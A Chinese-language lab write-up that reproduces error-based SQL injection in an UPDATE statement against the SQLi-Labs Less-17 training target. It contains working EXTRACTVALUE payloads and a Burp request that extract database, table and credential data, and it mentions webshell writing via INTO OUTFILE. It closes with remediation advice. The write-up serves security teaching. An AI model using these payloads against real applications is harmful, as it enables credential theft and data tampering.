# 漏洞复现报告：SQLi-Labs Less-17 – UPDATE 注入（报错注入）

## 1. 漏洞概述

- **漏洞类型**：SQL 注入 – UPDATE 语句报错注入（单引号闭合）  
- **风险等级**：高危（可导致数据库信息泄露、数据篡改，甚至结合文件写入获取服务器权限）  
- **影响范围**：所有未使用参数化查询的 PHP + MySQL 应用，尤其密码修改功能  

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）+ MySQL 5.7  
- **攻击机**：本机（浏览器 + Burp Suite）  
- **辅助工具**：浏览器开发者工具、Burp Suite Repeater  

## 3. 漏洞原理分析

Less-17 是一个密码重置表单，后端代码直接将用户输入的密码拼接到 `UPDATE` 语句中：

```
sql = "UPDATE users SET password='\)passwd' WHERE username='$uname'";
```

注入点位于 `password` 字段，使用单引号闭合。由于 `UPDATE` 语句没有回显位，无法使用 `UNION` 查询，因此采用报错注入（`EXTRACTVALUE` 或 `UPDATEXML`）提取数据。

**特殊限制**：在 `UPDATE` 中直接查询同一张表（如 `SELECT * FROM users`）会报错 `You can't specify target table 'users' for update in FROM clause`，需要使用子查询别名绕过。

## 4. 复现步骤

### 4.1 构建 Payload

爆当前数据库名：

```
1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT DATABASE()), 0x7e)) #
```

爆表名：

```
1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT GROUP_CONCAT(TABLE_NAME) FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA=DATABASE()))) #
```

爆列名：

```
1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT GROUP_CONCAT(COLUMN_NAME) FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME='users'))) #
```

爆数据：

```
1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT GROUP_CONCAT(username,0x7e,password) FROM (SELECT * FROM users) x))) #
```

### 4.2 发送请求

使用 Burp Suite 拦截 POST 请求，修改 `passwd` 参数为目标 payload。例如：

```
POST /Less-17/ HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
uname=admin&passwd=1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT DATABASE()), 0x7e)) #
```

页面返回的错误信息中会包含数据库名，例如：

```
XPATH syntax error: '~security~'
```

### 4.3 验证原理

查看返回的 HTML 源码，错误信息被嵌入到页面中。通过逐步替换 `SELECT` 子句，可以提取出 `users` 表中的所有用户名和密码。

**分片提取长数据**（`EXTRACTVALUE` 最多返回 32 字符）：

```
1' AND EXTRACTVALUE(1, CONCAT(0x7e, SUBSTR((SELECT GROUP_CONCAT(username,0x7e,password) FROM (SELECT * FROM users) x), 1, 30))) #
```

## 5. 风险分析

- 攻击者可获取数据库中所有用户的凭证（用户名 + 密码哈希），进一步尝试破解或登录其他系统  
- 若数据库用户具有 `FILE` 权限且 `secure_file_priv` 允许，可尝试 `INTO OUTFILE` 写入 Webshell，直接控制服务器  
- 由于 `UPDATE` 语句执行后会修改数据，攻击者甚至可以篡改管理员密码，造成持久化控制  

## 6. 修复建议

- **根本修复**：使用参数化查询（Prepared Statement），避免拼接 SQL

```
stmt =conn->prepare("UPDATE users SET password=? WHERE username=?");
stmt->bind_param("ss",\)passwd, $uname);
$stmt->execute();
```

- **输入过滤**：对用户名和密码进行白名单校验（仅允许字母、数字、特定符号）  
- **最小权限**：数据库连接用户不应拥有 `FILE` 权限，设置 `secure_file_priv` 为空或指定目录  
- **错误处理**：关闭生产环境的 `display_errors`，防止错误信息泄露  

## 7. 参考资料

- SQLi-Labs 源码（`Less-17/index.php`）  
- [MySQL 官方文档：UPDATE Syntax](https://dev.mysql.com/doc/refman/8.0/en/update.html)  
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)  
- [MySQL Error-based Injection using Extractvalue](https://www.exploit-db.com/docs/english/13068-error-based-injection-using-extractvalue.pdf)